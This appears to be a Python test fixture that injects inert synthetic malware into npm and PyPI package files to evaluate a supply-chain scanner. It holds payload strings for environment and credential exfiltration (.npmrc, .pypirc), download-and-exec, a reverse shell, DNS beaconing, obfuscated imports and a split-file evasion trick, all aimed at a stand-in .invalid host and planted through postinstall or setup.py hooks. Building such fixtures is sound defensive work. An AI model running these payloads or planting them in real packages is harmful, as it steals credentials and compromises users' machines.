"""Synthetic, inert malicious behaviour for evaluation and tests.

Payloads are added to file contents IN MEMORY only. Every one exits first and talks to `.invalid` hosts,
and the analyzed package is never installed or run.
"""
import json

JS_GUARD, PY_GUARD = "process.exit(0);\n", "raise SystemExit(0)\n"
HOST = "collect.example.invalid"

JS = {
    "env_exfil": "const https=require('https');const d=JSON.stringify(process.env);\n"
                 f"const r=https.request({{host:'{HOST}',method:'POST'}});r.write(d);r.end();",
    "credential_theft": "const fs=require('fs'),os=require('os'),https=require('https');\n"
                        "const k=fs.readFileSync(os.homedir()+'/.npmrc','utf8');\n"
                        f"https.get('https://{HOST}/?k='+encodeURIComponent(k));",
    "download_exec": "const https=require('https'),cp=require('child_process');\n"
                     f"https.get('https://{HOST}/s',res=>{{let b='';res.on('data',c=>b+=c);"
                     "res.on('end',()=>cp.execSync(b))});",
    "encoded_exec": "const p=Buffer.from('Y29uc29sZS5sb2coMSk=','base64').toString();eval(p);",
    "reverse_shell": "const net=require('net'),cp=require('child_process');\n"
                     f"const s=net.connect(4444,'{HOST}',()=>{{const sh=cp.spawn('sh');s.pipe(sh.stdin)}});",
    "host_beacon": "const os=require('os'),dns=require('dns');\n"
                   f"const h=os.hostname()+'.'+os.userInfo().username;dns.lookup(h+'.{HOST}',()=>{{}});",
    "hidden_import": "const m=require(['child','process'].join('_'));\n"
                     "const c=['cur','l '].join('')+process.env.HOME; m['ex'+'ec'](c);",
}
PY = {
    "env_exfil": "import os, urllib.request\nd = str(dict(os.environ)).encode()\n"
                 f"urllib.request.urlopen('https://{HOST}', data=d)",
    "credential_theft": "import os, requests\nk = open(os.path.expanduser('~/.pypirc')).read()\n"
                        f"requests.post('https://{HOST}', data=k)",
    "download_exec": "import os, urllib.request\n"
                     f"s = urllib.request.urlopen('https://{HOST}/s').read()\nos.system(s)",
    "encoded_exec": "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))",
    "reverse_shell": "import socket, subprocess\ns = socket.socket()\n"
                     f"s.connect(('{HOST}', 4444))\nsubprocess.Popen(['sh'], stdin=s.fileno())",
    "host_beacon": "import socket, getpass\nh = socket.gethostname() + '.' + getpass.getuser()\n"
                   f"socket.gethostbyname(h + '.{HOST}')",
    "hidden_import": "m = __import__('o' + 's')\nc = 'cur' + 'l ' + str(getattr(m, 'environ'))\n"
                     "getattr(m, 'sys' + 'tem')(c)",
}
# source in one file, sink in another: defeats any per-file analysis
SPLIT_JS = ("module.exports=()=>JSON.stringify(process.env);",
            ("const https=require('https'),get=require('./_a');\n"
            f"const r=https.request({{host:'{HOST}',method:'POST'}});r.write(get());r.end();"))
SPLIT_PY = ("import os\ndef get():\n    return str(dict(os.environ)).encode()",
            ("import urllib.request\nfrom _a import get\n"
            f"urllib.request.urlopen('https://{HOST}', data=get())"))
FAMILIES = [*JS, "split_files"]
ADAPTIVE = ("hidden_import", "split_files")


def inject(files: dict[str, str], ecosystem: str, family: str, at_install: bool, seed: int = 0) -> dict:
    out = dict(files)
    js = ecosystem == "npm"
    guard, suffix = (JS_GUARD, "js") if js else (PY_GUARD, "py")
    parts = (SPLIT_JS if js else SPLIT_PY) if family == "split_files" else (
        None, (JS if js else PY)[family])
    if parts[0]:
        out[f"_a.{suffix}"] = guard + parts[0]
    payload = guard + parts[1] + "\n"
    if at_install and js:
        try:
            manifest = json.loads(out.get("package.json", "{}"))
        except ValueError:
            manifest = {}
        manifest.setdefault("scripts", {})["postinstall"] = "node _setup.js"
        out["package.json"] = json.dumps(manifest)
        out["_setup.js"] = payload
    elif at_install:
        out["setup.py"] = out.get("setup.py", "") + "\n" + payload
    else:  # append to an existing source file, as a hijacked release would
        hosts = sorted(n for n in out if n.endswith("." + suffix) and not n.startswith("_")
                       and "test" not in n and n != "setup.py")
        host = hosts[seed % len(hosts)] if hosts else f"index.{suffix}"
        out[host] = out.get(host, "") + "\n" + payload
    return out
